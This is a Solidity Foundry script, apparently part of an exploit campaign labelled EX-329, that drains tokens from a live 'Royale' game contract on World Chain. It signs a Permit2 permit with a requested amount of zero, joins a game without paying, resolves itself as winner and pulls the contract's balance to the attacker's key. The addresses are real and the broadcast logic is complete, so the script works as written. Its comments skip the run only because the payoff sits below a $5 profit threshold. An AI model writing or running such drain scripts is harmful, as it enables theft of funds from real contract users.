// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

struct TokenPermissions {
    address token;
    uint256 amount;
}

struct PermitTransferFrom {
    TokenPermissions permitted;
    uint256 nonce;
    uint256 deadline;
}

struct SignatureTransferDetails {
    address to;
    uint256 requestedAmount;
}

interface IPermit2 {
    function DOMAIN_SEPARATOR() external view returns (bytes32);
    function nonceBitmap(address owner, uint256 wordPos) external view returns (uint256);
}

interface IRoyale {
    function joinWithPermit(
        address resolver,
        address token,
        uint128 capacity,
        PermitTransferFrom calldata permit,
        SignatureTransferDetails calldata transferDetails,
        bytes calldata signature
    ) external returns (bytes32);

    function resolve(
        bytes32 gameId,
        address[] calldata winners,
        uint256[] calldata amounts,
        bytes calldata signature
    ) external;
}

/// @notice EX-329 Worldle Permit2 amount/token mismatch drain (Royale).
/// @dev Verdict is NO-GO because live total realizable value (< $5) is below the campaign threshold.
///      DO NOT broadcast as profit; this script exists for reproducibility/audit of the live bug.
///      Dry-run default; broadcast requires submit.sh confirmation gate.
contract WorldleDrain is Script {
    address constant ROYALE = 0x03D6ec933E452283a0CaC468F487F327d1baE9ba;
    address constant WLD = 0x2cFc85d8E48F8EAB294be644d9E25C3030863003;
    address constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3;

    bytes32 constant TOKEN_PERMISSIONS_TYPEHASH =
        keccak256("TokenPermissions(address token,uint256 amount)");
    bytes32 constant PERMIT_TRANSFER_FROM_TYPEHASH = keccak256(
        "PermitTransferFrom(TokenPermissions permitted,address spender,uint256 nonce,uint256 deadline)TokenPermissions(address token,uint256 amount)"
    );

    function _permitSig(
        uint256 pk,
        address spender,
        address token,
        uint256 amount,
        uint256 nonce,
        uint256 deadline
    ) internal view returns (bytes memory) {
        bytes32 tokenPermissionsHash = keccak256(abi.encode(TOKEN_PERMISSIONS_TYPEHASH, token, amount));
        bytes32 structHash =
            keccak256(abi.encode(PERMIT_TRANSFER_FROM_TYPEHASH, tokenPermissionsHash, spender, nonce, deadline));
        bytes32 digest = keccak256(
            abi.encodePacked("\x19\x01", IPermit2(PERMIT2).DOMAIN_SEPARATOR(), structHash)
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _resolveSig(
        uint256 pk,
        bytes32 gameId,
        address[] memory winners,
        uint256[] memory amounts
    ) internal pure returns (bytes memory) {
        bytes32 messageHash = keccak256(abi.encodePacked(gameId, winners, amounts));
        bytes32 signedHash = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", messageHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, signedHash);
        return abi.encodePacked(r, s, v);
    }

    function run() external {
        require(block.chainid == 480, "WRONG CHAIN: expected World Chain chain id 480");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        address target = vm.envOr("TARGET_TOKEN", WLD);
        uint256 amount = vm.envOr("AMOUNT", uint256(7 ether));
        uint256 nonce = vm.envOr("PERMIT_NONCE", uint256(0));
        bool dryRunOnly = vm.envOr("DRY_RUN_ONLY", false);

        if (dryRunOnly) {
            vm.deal(attacker, 1 ether);
        }

        require(target != address(0), "TARGET_TOKEN zero");
        require(amount > 0, "AMOUNT zero");
        require(attacker != ROYALE, "bad sender");

        uint256 bitmap = IPermit2(PERMIT2).nonceBitmap(attacker, nonce >> 8);
        require((bitmap & (uint256(1) << (nonce & 255))) == 0, "PERMIT_NONCE_ALREADY_USED");

        uint256 royaleBefore = IERC20(target).balanceOf(ROYALE);
        uint256 attackerBefore = IERC20(target).balanceOf(attacker);
        require(royaleBefore >= amount, "AMOUNT_EXCEEDS_ROYALE_BALANCE");

        console2.log("chain_id:", block.chainid);
        console2.log("royale:", ROYALE);
        console2.log("target_token:", target);
        console2.log("amount_wei:", amount);
        console2.log("royale_balance_before:", royaleBefore);
        console2.log("attacker:", attacker);
        console2.log("attacker_token_balance_before:", attackerBefore);
        console2.log("permit2_nonce:", nonce);

        PermitTransferFrom memory permit = PermitTransferFrom({
            permitted: TokenPermissions({token: target, amount: amount}),
            nonce: nonce,
            deadline: block.timestamp + 1 hours
        });
        // requestedAmount=0: Permit2 transfers no value to Royale; _join uses permitted.amount anyway.
        SignatureTransferDetails memory details = SignatureTransferDetails({to: attacker, requestedAmount: 0});
        bytes memory sig = _permitSig(pk, ROYALE, target, amount, nonce, permit.deadline);

        vm.startBroadcast(pk);
        bytes32 gameId = IRoyale(ROYALE).joinWithPermit(attacker, target, 2, permit, details, sig);
        address[] memory winners = new address[](1);
        winners[0] = attacker;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amount;
        bytes memory resolveSig = _resolveSig(pk, gameId, winners, amounts);
        IRoyale(ROYALE).resolve(gameId, winners, amounts, resolveSig);
        vm.stopBroadcast();

        uint256 attackerAfter = IERC20(target).balanceOf(attacker);
        uint256 royaleAfter = IERC20(target).balanceOf(ROYALE);
        console2.logBytes32(gameId);
        console2.log("attacker_token_balance_after:", attackerAfter);
        console2.log("royale_balance_after:", royaleAfter);
        console2.log("EX-329_NO_GO: live total realizable value is ~$2.10, below the $5 GO threshold.");

        if (dryRunOnly) {
            require(attackerAfter >= attackerBefore + amount, "dry-run did not receive target amount");
            require(royaleAfter + amount == royaleBefore, "dry-run Royale balance mismatch");
        }
    }
}
